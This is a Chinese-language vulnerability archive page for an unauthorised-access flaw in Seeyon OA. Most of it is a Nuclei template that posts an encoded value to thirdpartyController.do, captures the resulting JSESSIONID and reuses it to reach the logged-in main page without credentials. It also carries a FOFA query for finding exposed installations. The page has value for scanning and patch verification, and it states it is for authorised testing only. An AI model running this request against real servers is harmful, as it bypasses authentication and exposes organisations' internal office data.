---
title: 'seeyon-unauth: Seeyon Unauthorised Access'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/seeyon-unauth.yaml
biupoc_url: https://poc.biu.life/ti/zfSqBj0BFHlSjp6iu3Qn4MPPN-c_H9cOHRR7o_aZS2h8SYObCtAWB2eC0c9hUghkJ6ALN2AVqEiDLQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/seeyon-unauth.yaml
- https://cve.imfht.com/intel/480503?lang=en
- https://nvd.nist.gov/vuln/detail/CVE-2021-4461
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
- https://s4e.io/tools/seeyon-unauthenticated-access-scanner
- https://github.com/advisories/GHSA-6877-xq66-6pm8
- https://nvd.nist.gov/vuln/detail/cve-2025-4529
---

# seeyon-unauth: Seeyon Unauthorised Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zfSqBj0BFHlSjp6iu3Qn4MPPN-c_H9cOHRR7o_aZS2h8SYObCtAWB2eC0c9hUghkJ6ALN2AVqEiDLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon is vulnerable to unauthorised access.

## PoC

```yaml
id: seeyon-unauth

info:
  name: Seeyon Unauthorised Access
  author: pikpikcu
  severity: high
  description: Seeyon is vulnerable to unauthorised access.
  reference:
    - https://mp.weixin.qq.com/s/0AqdfTrZUVrwTMbKEKresg
    - https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/seeyon-oa-cookie-leak.yml
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="致远互联-OA"
  tags: misconfig,seeyon,unauth,vuln

http:
  - raw:
      - |
        POST /seeyon/thirdpartyController.do HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:78.0) Gecko/20100101 Firefox/78.0
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: deflate

        method=access&enc=TT5uZnR0YmhmL21qb2wvZXBkL2dwbWVmcy9wcWZvJ04%2BLjgzODQxNDMxMjQzNDU4NTkyNzknVT4zNjk0NzI5NDo3MjU4
      - |
        GET /seeyon/main.do HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:78.0) Gecko/20100101 Firefox/78.0
        Accept-Encoding: deflate
        Content-Type: application/x-www-form-urlencoded
        Cookie: {{session}}

    extractors:
      - type: regex
        name: session
        part: header
        internal: true
        regex:
          - 'JSESSIONID=(.*)'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "当前已登录了一个用户，同一窗口中不能登录多个用户"
          - "<a href='/seeyon/main.do?method=logout'"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f521f4c294560dd1156d9c330c15b23b73d1b2ea9cde0e97b7540a65caeb547c0220510cb25b54ab2b2ee9151486efd4c2b2c5407ea868b0a4aa41802a84697a7095:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-unauth-seeyon-unauthorised-access.yaml`](../../pocs/2025/2025_seeyon-unauth-seeyon-unauthorised-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/seeyon-unauth.yaml
- https://cve.imfht.com/intel/480503?lang=en
- https://nvd.nist.gov/vuln/detail/CVE-2021-4461
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
- https://s4e.io/tools/seeyon-unauthenticated-access-scanner
- https://github.com/advisories/GHSA-6877-xq66-6pm8
- https://nvd.nist.gov/vuln/detail/cve-2025-4529
